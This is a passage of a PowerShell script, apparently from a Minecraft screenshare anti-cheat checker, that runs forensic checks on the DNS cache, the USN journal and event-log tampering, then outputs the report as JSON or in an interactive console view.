            [McSsChecker.ForensicScanner]::ScanWindowsForensics($isAdmin, $gameDirs, $report)

            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("проверяю dns-кэш и usn journal") }
            Invoke-DnsCacheCheck -Report $report
            Invoke-UsnJournalCheck -Report $report -IsAdmin $isAdmin

            if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::SetDancerStatus("анти-ss: eventlog, службы, defender, таймлайн") }
            Invoke-AntiSsChecks -Report $report
            Invoke-EventLogTamperingCheck -Report $report
        }

        Finalize-ReportSummary -Report $report
        $swTotal.Stop()
        $report.TotalTimeMs = [Math]::Round($swTotal.Elapsed.TotalMilliseconds, 1)
    }
    finally {
        if (-not $jsonOut) { [McSsChecker.EnjoyConsoleUi]::StopDancer() }
    }

    if ($jsonOut) {
        Write-Output ([McSsChecker.ForensicScanner]::ToJson($report))
        break
    }

    if ($noPause) {
        [McSsChecker.EnjoyConsoleUi]::PrintStaticSummary($report)
        break
    }

    $next = [McSsChecker.EnjoyConsoleUi]::ShowInteractiveResults($report)
    if ($next -ne "menu") { break }
}